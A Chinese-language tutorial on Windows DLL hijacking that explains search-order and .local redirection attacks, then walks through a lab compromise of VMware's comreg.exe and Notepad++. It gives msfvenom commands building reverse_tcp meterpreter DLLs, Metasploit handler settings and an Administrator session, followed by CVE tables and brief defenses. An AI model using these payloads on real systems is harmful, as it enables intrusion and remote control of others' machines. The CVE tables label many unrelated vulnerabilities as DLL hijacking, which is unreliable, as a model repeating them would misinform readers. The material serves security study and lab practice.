# **· 基本原理**

## ( 一 ) 什么是DLL机制

> **DLL（Dynamic Link Library，动态链接库）** 是Windows操作系统中用于实现**代码共享和模块化**的机制。其核心特点是**在程序运行时动态加载**，而非编译时静态链接。

`动态链接`

- **静态链接**：库代码在编译时直接嵌入程序，导致多个程序重复占用磁盘和内存
- **动态链接**：程序在运行时按需调用DLL中的函数，多个程序可共享同一DLL的同一份内存副本，节省资源

`代码复用与模块化`

- 将通用功能（如系统API、图形处理、硬件驱动）封装成DLL，供多个程序调用
- 支持模块化开发，方便更新（如升级DLL无需重新编译整个程序）

`运行时加载方式`

- **隐式加载**：程序启动时自动加载DLL（通过导入表声明）
- **显式加载**：运行时通过API（`LoadLibrary`、`GetProcAddress`）手动加载和调用

`内存共享与安全性`

- DLL的代码段可被多个进程共享，但数据段通常独立（每个进程有私有副本）
- 恶意DLL可能被劫持或注入，成为安全漏洞（如DLL劫持攻击）

## ( 二 ) DLL搜索顺序机制

> Windows应用程序加载DLL时，会按照特定顺序搜索目录：

`1`**应用程序所在目录**

`2`**系统目录**（C:\Windows\System32）

`3`**16位系统目录**（C:\Windows\System）

`4`**Windows目录**（C:\Windows）

`5`**当前工作目录**

`6`**PATH环境变量中的目录**

## ( 三 ) 漏洞核心

> 当高权限进程（如服务、系统进程）从**不安全路径**加载DLL时，攻击者可以`将恶意DLL放置在搜索顺序更靠前的位置`，从而被优先加载执行。
>

##  ( 四 ) 两种主要类型

| 攻击类型                  | 目标DLL状态               | 利用方式                                                     | 示例                       |
| :------------------------ | :------------------------ | :----------------------------------------------------------- | :------------------------- |
| **类型1：未签名/缺失DLL** | DLL不存在于系统或程序目录 | 创建同名恶意DLL                                              | comreg.exe缺少version.dll  |
| **类型2：已存在DLL劫持**  | DLL已存在于系统目录       | 1. PATH环境变量控制 2. .local重定向 3. 符号链接 4. 工作目录控制 | 替换phpStudy的php_curl.dll |

### 1.未签名/缺失DLL劫持`***`

> 应用程序尝试加载不存在的DLL
>
> 当应用程序尝试加载一个**不存在**或**未签名**的DLL时，攻击者可以在搜索路径的早期目录中放置同名的恶意DLL，系统会优先加载这个恶意文件。

#### 1.1 Windows DLL搜索顺序

![1769866938450](images/1769866938450.png)

#### 1.2 攻击前提条件

`应用程序调用了未经验证的DLL（通常是相对路径）`

`目标DLL不存在于系统目录或应用程序目录`

`攻击者对搜索路径中的某个目录有写权限`

#### 1.3 攻击步骤

![1769867075045](images/1769867075045.png)

```bash
# 简单来说，就是如果一个应用程序需要调用某个dll，例如hello.dll，但是这个dll在其他位置（例如Windows目录），这时如果攻击者在该应用程序所在目录下植入一个同名的恶意dll，这时应用程序按照搜索顺序，就会优先调用所在目录下的dll，从而导致劫持
# !需要注意!:这种情况只对第三方dll，非系统dll有效，如果是系统dll，例如system32.dll是无法劫持的
```

#### 1.4 劫持情况

##### <1> 核心系统DLL

`对于System32中的核心系统DLL，通常不会被劫持`

![1769868223042](images/1769868223042.png)

**关键机制**：

- **Known DLLs机制**：Windows在注册表`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`中维护了一个已知DLL列表
- 这些DLL（如kernel32.dll、user32.dll、ntdll.dll等）会**直接**从System32加载，**跳过**应用程序目录

##### <2> 非系统DLL

`对于非系统DLL,可能会被劫持`

![1769868358042](images/1769868358042.png)

#### 1.5 场景示例

`场景1：缺失DLL劫持`

```c
// 应用程序代码示例
HINSTANCE hDll = LoadLibrary("MissingDll.dll");
// 如果MissingDll.dll不存在于System32，但存在于当前目录...
```

`场景2：未签名DLL劫持`

```c
// 应用程序可能不验证DLL签名
// 或者验证逻辑可被绕过
if(!VerifyDigitalSignature("ThirdParty.dll")) {
    // 可能继续加载或给出警告
    LoadLibrary("ThirdParty.dll"); // 仍然加载
}
```

> `tips:`那dll都缺失了，应用程序不报错吗，运行不起来怎么劫持？
>
> ```bash
> # 为什么缺失DLL的应用程序还能运行？
> 1. 延迟加载
>   - DLL不是程序启动时立即加载
>   - 只在需要调用该DLL的函数时才加载
>   - 如果程序流程没有用到该DLL的函数，DLL永远不会被加载
> 2. 条件加载
>   - 程序根据条件决定是否加载DLL
> ```
>
> `程序不一定会报错，因为很多DLL是可选加载的`
>
> 程序可能运行正常，只是某些功能不可用
>
> 劫持时机：当程序需要那个功能时才会加载DLL
>
> 攻击者的机会：放置恶意DLL，等待程序在某个时刻加载它
>
> `这就是为什么DLL劫持是有效的提权技术`
>
> 静默等待：恶意DLL放在那里，不立即触发
>
> 时机成熟：当用户执行某个操作或程序需要某个功能时触发
>
> 权限继承：以父进程的权限执行恶意代码

### 2.已存在DLL劫持`***`

> **已存在DLL劫持**是指合法DLL确实存在，但攻击者通过操纵DLL加载顺序或路径，使系统优先加载恶意DLL而不是合法的DLL。

#### 1.1 DLL重定向攻击

> Windows支持应用程序将DLL放在程序目录的子目录中，系统会优先加载这些本地DLL。

`重定向目录结构`

```bash
C:\Program\App\
├── app.exe             # 应用程序
├── kernel32.dll        # 不会被重定向（系统DLL）
└── App.local\          # 重定向目录
    └── user32.dll      # 恶意DLL，优先于系统加载
```

`示例`

```powershell
# 创建.local文件触发重定向
echo. > "C:\Program\VulnerableApp\vuln.exe.local"

# 放置恶意DLL到应用程序目录
copy malicious.dll "C:\Program\VulnerableApp\user32.dll"

# 或者使用.local目录
mkdir "C:\Program\VulnerableApp\vuln.exe.local"
copy malicious.dll "C:\Program\VulnerableApp\vuln.exe.local\user32.dll"
```

#### 1.2 搜索顺序绕过攻击

> 关键攻击点：当前工作目录（CWD）在PATH环境变量之前被搜索！

![1769869654611](images/1769869654611.png)

`流程`

![1769870050241](images/1769870050241.png)

#### 1.3 符号链接与硬链接攻击

`符号链接攻击（Windows 10+）`

```powershell
# 创建符号链接指向恶意DLL
mklink "C:\Program\App\legit.dll" "C:\Evil\malicious.dll"

# 应用程序加载流程：
# 1. 请求legit.dll
# 2. 跟随符号链接
# 3. 加载malicious.dll
```

`硬链接攻击`

```powershell
# 创建硬链接（需要管理员权限）
fsutil hardlink create "C:\Program\App\system.dll" "C:\Evil\malware.dll"

# 两个路径指向同一个文件
# 看似加载系统DLL，实际加载恶意代码
```

---

# **· 漏洞利用**

## ( 一 ) 信息收集

> 安装Process Monitor：https://learn.microsoft.com/en-us/sysinternals/downloads/procmon

> 查找测试目标程序

`在Windows上查找可能的目标`

```powershell
# 方法1：使用PowerShell查找未签名应用
Get-ChildItem "C:\Program Files", "C:\Program Files (x86)" -Recurse -Filter *.exe |
    Where-Object {$_.VersionInfo.OriginalFilename -eq $null -or 
    (Get-AuthenticodeSignature $_.FullName).Status -ne "Valid"} |
    Select-Object FullName
```

![1769861158971](images/1769861158971.png)

```powershell
# 方法2：查找系统服务使用的可执行文件
Get-WmiObject Win32_Service | Select-Object Name, PathName | 
    Where-Object {$_.PathName -like "*.exe*"} |
    Format-List
```

![1769861207661](images/1769861207661.png)

```powershell
# 方法3：查找计划任务
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike "\Microsoft*"} |
    ForEach-Object {
        $action = $_.Actions
        if ($action.Execute -like "*.exe") {
            [PSCustomObject]@{
                TaskName = $_.TaskName
                ExecutePath = $action.Execute
                RunAsUser = $_.Principal.UserId
            }
        }
    }
```

![1769861253003](images/1769861253003.png)

> 分析一下

```bash
# 已确认的未签名可执行文件
C:\Program Files\Common Files\VMware\Drivers\vss\comreg.exe
```

- **特点**：VMware组件，可能以SYSTEM权限运行
- **位置**：C:\Program Files\Common Files\VMware\Drivers\vss\
- **优势**：未签名，更容易被劫持

```bash
# 潜在的服务目标
Name     : ALG
PathName : C:\Windows\System32\alg.exe  # Application Layer Gateway Service

Name     : SNMPTRAP
PathName : C:\Windows\System32\snmptrap.exe  # SNMP Trap

Name     : VMTools
PathName : "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"  # VMware Tools

Name     : VGAuthService
PathName : "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"

Name     : Tenable Nessus
PathName : "C:\Program Files\Tenable\Nessus\nessus-service.exe"  # 安全扫描工具

Name     : phpStudySrv
PathName : C:\phpstudy_pro\COM\phpStudyServer.exe -SCM  # PHP环境

Name     : VulnService
PathName : C:\temp\malicious.exe  # 测试/恶意服务
```

```bash
# 计划任务目标
WuMgrNoUAC : C:\Users\Administrator\Desktop\WuMgr_v1.1b\wumgr.exe
```

- **特点**：桌面程序，Administrator权限运行
- **优势**：从用户目录运行，目录可写

## ( 二 ) 未签名/缺失DLL劫持

`针对comreg.exe`

### 1. 分析comreg.exe的DLL依赖

```powershell
# 如果目标没有运行，把它运行起来
Start-Process "C:\Program Files\Common Files\VMware\Drivers\vss\comreg.exe"
```

```bash
# 运行：procmon.exe
# 设置过滤器：Process Name is comreg.exe, Operation is LoadImage
# 运行comreg.exe并观察加载的DLL
```

![1769862655712](images/1769862655712.png)

![1769862740546](images/1769862740546.png)

![1769862706862](images/1769862706862.png)

### 2. 创建测试脚本快速查找缺失DLL

```powershell
# QuickTest-DLLHijack.ps1(保存为.ps1文件，右键powershell运行)
$target = "C:\Program Files\Common Files\VMware\Drivers\vss\comreg.exe"
$testDir = Split-Path $target -Parent

# 常见DLL列表
$commonDlls = @(
    "version.dll", "winhttp.dll", "d3d9.dll", "msimg32.dll", 
    "winmm.dll", "wsock32.dll", "lpk.dll", "usp10.dll",
    "dwmapi.dll", "uxtheme.dll", "crypt32.dll", "wintrust.dll"
)

Write-Host "测试目标: $target" -ForegroundColor Yellow
Write-Host "测试目录: $testDir"`n -ForegroundColor Cyan

foreach ($dll in $commonDlls) {
    $dllPath = Join-Path $testDir $dll
    
    # 检查DLL是否存在
    if (-not (Test-Path $dllPath)) {
        Write-Host "[+] 可劫持: $dll 不存在于 $testDir" -ForegroundColor Green
        
        # 创建测试DLL
        $testContent = @"
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        MessageBox(NULL, L"DLL Hijack Test!", L"成功", MB_OK);
        system("echo DLL Hijacked from $dll > C:\dll_hijack_test.txt");
    }
    return TRUE;
}
"@
        # 保存代码
        $testContent | Out-File "C:\Users\Public\$dll.c" -Encoding ASCII
        Write-Host "   测试代码已保存到: C:\Users\Public\$dll.c"
    } else {
        Write-Host "[-] 已存在: $dll" -ForegroundColor Gray
    }
}
```

![1769863178108](images/1769863178108.png)

> 使用version.dll，很多程序都需要用

### 3. MSF生成恶意DLL

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f dll -o version.dll
```

![1769863628397](images/1769863628397.png)

### 4. 将version.dll复制到目标目录

![1769863831088](images/1769863831088.png)

### 5. msf启用监听

```bash
msf6 > use exploit/multi/handler 
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.0.104
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > run
```

> dll劫持成功

![1769864117269](images/1769864117269.png)

## ( 三 ) 已存在DLL劫持

> 发现目标有notepad++

### 1. 找到notepad++.exe加载的DLL

![1769943098125](images/1769943098125.png)

> 就选择NppExport.dll

### 2. msf生成载荷

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.101 LPORT=4444 -f dll -o NppExport.dll
```

![1769943278830](images/1769943278830.png)

### 3. 上传恶意dll

> 原dll位于`C:\Program Files\Notepad++\plugins\NppExport\NppExport.dll`
>
> 由于搜索顺序优先搜索应用程序所notepad++.exe在目录，也就是`C:\Program Files\Notepad++\`,所以把恶意dll放在这里

![1769943544225](images/1769943544225.png)

### 4. msf执行监听

```bash
msf6 > use exploit/multi/handler 
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.0.0.104
msf6 exploit(multi/handler) > set LPORT 4444
run
```

> 监听后，使用notepad++随便保存或导出一个文件，使应用程序调用NppExport.dll，劫持成功

![1769943940703](images/1769943940703.png)

```bash
[*] Started reverse TCP handler on 10.0.0.104:4444 
[*] Sending stage (201798 bytes) to 10.0.0.103
[*] Meterpreter session 1 opened (10.0.0.104:4444 -> 10.0.0.103:49949) at 2026-02-01 06:05:11 -0500
meterpreter > getuid
Server username: DESKTOP-K204L6M\Administrator
```

---

# **· 相关编号**

> 直接在Github搜索下载相关MS/CVE编号，根据说明文档编译利用

## ( 一 ) Microsoft官方DLL劫持安全公告

| 公告编号 | CVE编号       | 漏洞名称                                 | 影响Windows版本                                             | 严重等级 |
| :------- | :------------ | :--------------------------------------- | :---------------------------------------------------------- | :------- |
| MS10-046 | CVE-2010-2568 | Windows Shell LNK漏洞（Stuxnet蠕虫利用） | Windows XP SP3, Vista SP1/SP2, 7, Server 2003/2008          | 严重     |
| MS15-061 | CVE-2015-1738 | Windows内核模式驱动漏洞                  | Windows Vista SP2, 7 SP1, 8, 8.1, RT, Server 2003/2008/2012 | 重要     |
| MS17-012 | CVE-2017-0083 | Windows COM OLE自动化漏洞                | Windows Vista/7/8.1/10, Server 2008/2012/2016               | 重要     |
| MS19-064 | CVE-2019-0880 | Windows AppX部署服务提权漏洞             | Windows 10 1803/1809/1903, Server 2019                      | 重要     |
| MS20-083 | CVE-2020-1530 | Windows WalletService提权漏洞            | Windows 10 1809/1903/1909/2004, Server 2019                 | 重要     |

## ( 二 ) DLL劫持/重定向特定CVE

### 1. Windows系统DLL劫持漏洞

| CVE编号        | 年份 | 漏洞类型            | 影响Windows版本                        | 利用条件             |
| :------------- | :--- | :------------------ | :------------------------------------- | :------------------- |
| CVE-2010-2568  | 2010 | LNK文件DLL劫持      | Windows XP~7, Server 2003~2008         | 用户查看恶意快捷方式 |
| CVE-2015-0096  | 2015 | 任务计划程序DLL劫持 | Windows 7~8.1, Server 2008~2012        | 需要本地访问权限     |
| CVE-2017-8464  | 2017 | LNK文件DLL劫持变种  | Windows 7~10, Server 2008~2016         | 远程驱动/USB传播     |
| CVE-2018-8120  | 2018 | Win32k特权提升      | Windows 7 SP1, Server 2008 R2 SP1      | 需要本地访问权限     |
| CVE-2019-1405  | 2019 | UPnP服务提权        | Windows 7~10, Server 2008~2019         | 需要本地访问权限     |
| CVE-2020-0668  | 2020 | 服务跟踪漏洞        | Windows 7~10, Server 2008~2019         | 需要本地访问权限     |
| CVE-2021-1732  | 2021 | Win32k提权漏洞      | Windows 10 1809/1909/2004, Server 2019 | 需要本地访问权限     |
| CVE-2021-40444 | 2021 | MSHTML引擎漏洞      | Windows 7~10, Server 2008~2019         | 通过Office文档触发   |

### 2. 应用程序DLL劫持漏洞

| CVE编号       | 应用程序          | 影响版本         | 影响Windows版本   | 发现年份 |
| :------------ | :---------------- | :--------------- | :---------------- | :------- |
| CVE-2011-0101 | Microsoft Office  | Office 2007/2010 | Windows XP~7      | 2011     |
| CVE-2013-3906 | Windows图形组件   | 所有版本         | Windows Vista~8.1 | 2013     |
| CVE-2014-4114 | Windows OLE       | 所有版本         | Windows Vista~8.1 | 2014     |
| CVE-2015-2426 | Internet Explorer | IE 6~11          | Windows XP~10     | 2015     |
| CVE-2017-0261 | Office Graphics   | Office 2010~2016 | Windows 7~10      | 2017     |
| CVE-2019-0859 | Win32k组件        | 所有版本         | Windows 7~10      | 2019     |
| CVE-2020-0986 | Windows内核       | 所有版本         | Windows 7~10      | 2020     |
| CVE-2021-1675 | Windows打印服务   | 所有版本         | Windows 7~10      | 2021     |

## ( 三 ) 操作系统版本对应表

### 1. Windows 7及之前版本

| 操作系统            | 版本号 | 受影响的主要CVE                             | EOL日期   |
| :------------------ | :----- | :------------------------------------------ | :-------- |
| Windows XP          | NT 5.1 | CVE-2010-2568, CVE-2014-4114                | 2014/4/8  |
| Windows Vista       | NT 6.0 | CVE-2010-2568, CVE-2014-4114                | 2017/4/11 |
| Windows 7           | NT 6.1 | CVE-2010-2568, CVE-2015-0096, CVE-2017-8464 | 2020/1/14 |
| Windows Server 2003 | NT 5.2 | CVE-2010-2568                               | 2015/7/14 |
| Windows Server 2008 | NT 6.0 | CVE-2010-2568, CVE-2017-8464                | 2020/1/14 |

### 2. Windows 8/8.1

| 操作系统               | 版本号 | 受影响的主要CVE                             | EOL日期    |
| :--------------------- | :----- | :------------------------------------------ | :--------- |
| Windows 8              | NT 6.2 | CVE-2015-0096, CVE-2017-8464                | 2016/1/12  |
| Windows 8.1            | NT 6.3 | CVE-2015-0096, CVE-2017-8464, CVE-2019-1405 | 2023/1/10  |
| Windows Server 2012    | NT 6.2 | CVE-2015-0096, CVE-2017-8464                | 2023/10/10 |
| Windows Server 2012 R2 | NT 6.3 | CVE-2015-0096, CVE-2017-8464                | 2023/10/10 |

### 3. Windows 10

| 版本号 | 代号        | 发行日期   | 受影响的主要CVE              | 支持结束   |
| :----- | :---------- | :--------- | :--------------------------- | :--------- |
| 1507   | Threshold 1 | 2015/7/29  | CVE-2015-0096, CVE-2017-8464 | 2017/5/9   |
| 1511   | Threshold 2 | 2015/11/10 | CVE-2017-8464, CVE-2018-8120 | 2017/10/10 |
| 1607   | Redstone 1  | 2016/8/2   | CVE-2017-8464, CVE-2018-8120 | 2019/4/9   |
| 1703   | Redstone 2  | 2017/4/5   | CVE-2017-8464, CVE-2018-8120 | 2019/10/8  |
| 1709   | Redstone 3  | 2017/10/17 | CVE-2018-8120, CVE-2019-0880 | 2020/10/13 |
| 1803   | Redstone 4  | 2018/4/30  | CVE-2019-0880, CVE-2020-0668 | 2021/5/11  |
| 1809   | Redstone 5  | 2018/11/13 | CVE-2019-1405, CVE-2020-0668 | 2021/5/11  |
| 1903   | 19H1        | 2019/5/21  | CVE-2020-0668, CVE-2020-1530 | 2021/12/14 |
| 1909   | 19H2        | 2019/11/12 | CVE-2020-0668, CVE-2020-1530 | 2022/5/10  |
| 2004   | 20H1        | 2020/5/27  | CVE-2021-1732, CVE-2021-1675 | 2022/12/13 |
| 20H2   | -           | 2020/10/20 | CVE-2021-40444               | 2023/5/9   |
| 21H1   | -           | 2021/5/18  | CVE-2021-40444               | 2023/12/13 |
| 21H2   | -           | 2021/11/16 | 持续更新中                   | 2024/6/11  |

### 4. Windows Server版本

| 操作系统            | 版本号  | 受影响的主要CVE              | EOL日期    |
| :------------------ | :------ | :--------------------------- | :--------- |
| Windows Server 2016 | NT 10.0 | CVE-2017-8464, CVE-2020-0668 | 2027/1/12  |
| Windows Server 2019 | NT 10.0 | CVE-2019-1405, CVE-2020-1530 | 2029/1/9   |
| Windows Server 2022 | NT 10.0 | 持续更新中                   | 2031/10/14 |

---

# **· 防御**

> 1. 系统层面

- **启用DLL搜索安全策略**：

  ```reg
  SafeDllSearchMode=1
  CWDIllegalInDllSearch=1
  ```

- **应用最小权限原则**

- **及时更新系统和软件补丁**

- **使用Windows Defender/攻击面减少规则**

> 2. 应用程序层面

- **数字签名验证DLL**
- **使用绝对路径加载DLL**
- **启用ASLR/DEP保护**
- **设置加载程序配置（manifest）**

> 3. 管理监控

- **启用Windows事件日志监控**
- **定期审核程序目录权限**
- **使用AppLocker/软件限制策略**
- **监控异常DLL加载行为**

